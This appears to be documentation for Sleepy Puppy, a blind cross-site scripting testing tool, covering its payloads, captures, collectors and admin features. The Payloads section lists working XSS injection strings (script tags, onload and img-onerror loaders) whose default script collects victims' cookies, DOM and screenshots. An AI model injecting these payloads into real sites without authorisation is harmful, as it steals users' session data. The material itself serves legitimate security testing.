#Models
This section describes the models within Sleepy Puppy and how they interact together.  For an end-to-end example on using Sleepy Puppy, see the Tutorial section.

## Javascript
Javascript model allows you to define the JavaScript that will be executed when a Payload is triggered in a browser.  Sleepy Puppy ships with a few different JavaScripts demonstrating the flexibility of the tool.  The Default Javascript collects metadata including URL, Referrer, User Agent, DOM, Cookies, and generates a screenshot where the Payload executed.  

## Javascripts View
The default view just shows the name and description of each JavaScript.  To actually view the source, click the edit button.

![](http://i.imgur.com/T3Q3mgC.png)

## Editing and Creating JavaScripts
The editor provides syntax highlighting to make it easier to work on integrating your own JavaScripts into Sleepy Puppy.  

![](http://i.imgur.com/jQN0R7u.png)

When writing your own JavaScripts, the following Jinja2 templates are supported and will automatically be filled in by Sleepy Puppy:

* `{{callback_protocol}}` - Will insert the correct schema
* `{{hostname}}` - Hostname of the running server for callbacks
* `{{payload}}` - Payload identifier to associate the Capture or Collection with. 

If you would like to use the Generic Collector endpoint (described below), take a look at the `Generic Collector: IP Address` example included with Sleepy Puppy.   

## Payloads
Payloads are where you specify what and how you are testing the application. You provide some simple metadata as well as a placeholder where the application will automatically inject the JavaScript(s) configured for that payload.  By default, all Payloads are configured to use the Default JavaScript, which collects metadata and a screenshot where the Payload executes.

###Payloads View

![Payload View](http://i.imgur.com/5my7wHi.png)

The Payload view is a collection of all of the Paylods you have created for testing blind cross-site scripting. Payloads that have Captures will have a "Yes" in the Captured column.

You will notice the Snooze and Run Once icons in the Payload view.  If a Payload is "Snoozed", it will not execute any JavaScript if the Payload is executed.  If a Payload is set to "Run Once", the Payload will only execute JavaScript one time before disabling JavaScript execution.  

###Creating Payloads

![Payload](http://i.imgur.com/glwtsyc.png)

Payloads are the actual strings you will inject in applications to load JavaScripts to facilitate a capture.  Let's walk through each configuration option for Payloads:

####Javascripts
A number of Javascripts ship with Sleepy Puppy.  Here you can 'chain' JavaScripts together, where they will execute in order.  It should be noted that JavaScripts with Asynchronous calls may execute at different times than the order which they are evaluated.  You may define your own custom JavaScripts as well.  If you are curious on logging arbitrary data, take a look at the source code for the "Generic Collector: IP Address" JavaScript.

####Payload
Sleepy puppy provides a few basic XSS Payloads you can use for testing.  They are enumerated below:

```
'<script src=$1></script>'
'</script><script src=$1>'
'&lt;script src=$1&gt;&lt;/script&gt;
'&lt;/script&gt;&lt;script src=$1&gt;'
'" onload="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);" garbage="'
"""'"><img src=x onerror="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);">"""
"""Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36 '"><img src=x onerror="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);">"""
```

When creating Payloads, provide the Payload string. Use the $1 placeholder for the payload so Sleepy Puppy can automatically inject a Payload identifier and the JavaScript loader. 

Next, copy the Payload from the Payload View and inject it in the application you are testing.  

####URL 
_optional_
URL can be a useful way to keep track of where you are testing the Payload.  Depending on your use case you may find tracking to be easier by simply creating an Assessment for a group of Payloads but Sleepy Puppy provides you some flexibility on approach.  

####Method
_optional_
You can also specify the HTTP method of the URL you are testing.  

####Parameter
_optional_
An optional field to specify what parameter this payload was tested in.

####Snooze
The `Snooze` Boolean will stop captures for this Payload.  This may be useful if you have injected in an application that is getting a ton of traffic and you would like to stop notifications and/or data collection.  

####Run Once
The `Run Once` Boolean will only run once for the triggered Payload.  This may be useful for a site where you only want to demonstrate cross-site scripting but not collect a bunch of informations on users that trigger the XSS execution.  

If a Payload has already executed and this option wasn't enabled, it will not fire if it is then enabled.  This functionality works by checking the Database and will not execute any JavaScripts if it finds 1 or more Captures associated with the Payload.  

####Assessments
Here you can configure N number of assessments to organize your workflows as well as subscribe to email notifications when a Payload fires.  

## Captures
Captures are where you can view all of the triggered cross-site scripting events.  

###Captures View###
![Capture View](http://i.imgur.com/6Uq4fEE.png "Capture View")
After Sleepy Puppy collects a Capture, you can view a table containing the Captures.  We can see the URL, User Agent, Cookies, DOM, and a Screenshot associated with the capture.  

You can examine the captured cookies by clicking "View Cookies":

![Cookie View](http://i.imgur.com/6SRqsHB.png"Cookie View")

As well as the DOM, which also hightlights where in the code your payload was executed:

![DOM View](http://i.imgur.com/ddOkzIm.png "DOM View")

*NOTE*: The DOM will not highlight dynamic payloads (payloads that change/rewrite the DOM before execution).  

##Generic Collector##
The Generic Collector model provides a way for you to capture any textual data (currently binary is not supported) from any JavaScript loaded when a Payload fires.  This provides you the flexibility to do very customized JavaScript executions and still leverage the power of Sleepy Puppy notifications and persistence.

When writing JavaScripts for the Generic Collector your callback needs to provide the following POST parameters:

* `payload` - Payload identifier associated with this JavaScript.  Consider using the {{payload}} template.
* `javascript_name` - Name of the JavaScript for reference.
* `data` - Textual data in any format you choose (except Binary).

You can post this data back to: `"{{callback_protocol}}://{{hostname}}/generic_callback"`

###Generic Collector View
The Generic Collector provides you with a very simple view of relevant information including your data.  In the example below, we leveraged a script that made an Ajax call to determine the IP address of the client that executed the Payload.  We then placed that in the data parameter:

![](http://i.imgur.com/qv0iXFk.png)

##Access Log##
The Access Log provides an alternative way to potentially flag an injection issue.  Sometimes due to either specific restrictions in an environment, JavaScript namespace conflicts, browser instability or web application instability, a JavaScript may not execute.  If your Assessment has Access Log enabled, any Payloads associated with that assessment will log a record in the Access Log if a browser makes a get request that includes that Payload ID.

###Access Log View
The Access Log will provide you with the date the request was made, which Assessment was associated with the request, Referer (if included), User Agent, and IP address.  

![](http://i.imgur.com/S9WES5r.png)

##Users##
The User model allows you to specify email notifications for specific assessments.  A user can subscribe to notifications for multiple assessments.

###User View###
![User View](http://i.snag.gy/mG4wQ.jpg "User View")

There are two users in this example that will receive notifications when a capture is received for a particular assessment(s).

###Create User###
![Create User](http://i.snag.gy/1q38H.jpg "Create User")

Simply specify your email address and what assessments (if any) you would like to receive notifications for.  

##Assessment
An Assessment is a logical way to organize your workflows around XSS testing.  Assessments can be associated with Payloads to allow you to receive email notifications when Payloads execute.  Assessments can also be configured to log access requests to any Payload even if it doesn't fire, which may be useful if you are running into namespace conflicts or problems with executing JavaScripts on certain applications.

###Assessment View
The assessment view will display the name of the assessment as well if Access Log is enabled. 

![](http://i.imgur.com/mFngZNv.png)

###Create or Edit an Assessment
Simply specify the Assessment name and if you would like to enable the Access Log.

![](http://i.imgur.com/koHkMSC.png)

##Admin

Admin is where you can setup how user access to sleepy puppy. All users who are a member of the Admin model have the same permissions.

### Admin View
The Admin view lists the members who have access to sleepy puppy. In addition, an API key is generated that must be used to access the API.

![Admin View](http://i.snag.gy/vBtoN.jpg)

### Create an Admin Account

There are two ways to create an admin account. The first is via command line:

`python manage.py create_login foo`

The second is via the Admin page (once you are authenticated):

![new admin](http://i.snag.gy/t7cvX.jpg)